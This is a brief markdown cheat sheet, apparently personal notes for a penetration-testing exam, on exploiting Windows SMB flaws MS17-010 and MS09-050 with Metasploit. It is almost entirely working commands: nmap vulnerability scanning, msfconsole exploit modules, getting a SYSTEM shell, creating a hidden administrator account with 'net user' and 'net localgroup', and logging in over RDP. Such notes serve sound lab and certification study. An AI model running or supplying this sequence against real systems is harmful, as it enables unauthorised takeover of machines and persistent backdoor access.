## Note
* Not allow in exam

Enable debug in msfconsole
* set VERBOSE true
* set DBGTRACE true

## MS17-010 - CVE-2017-0143 - For Windows
* Search vulnerabilites by `nmap -p 139,445 -script=smb-vuln*  victim_ip`
* msfconsole
* search ms17-010

Check how success-rate
* use auxiliary/admin/smb/ms17_010_command
* set RHOSTS victim_ip
* run

Exploit
* use windows/smb/ms17_010_psexec
* show options
* set RHOST victim_ip
* run
* getsystem <====== Escalate <====== May not need
* getuid <========Get current privilege <====== May not need
* sessions 1 <====== May not need
* shell
* C:\WINNT\system32>net user newuser newpass /add
* C:\WINNT\system32>net localgroup administrators newuser /add
* rdesktop -u newuser -p newpass victim_ip <=========== May need to run this to open a dummy RDP if LoginError timeout

## ms09-050 - cve2009-3103 - For Windows
* search ms09-050
* use exploit/windows/smb/ms09_050_smb2_negotiate_func_index
* set RHOST victim_ip
* run
* shell
* ...
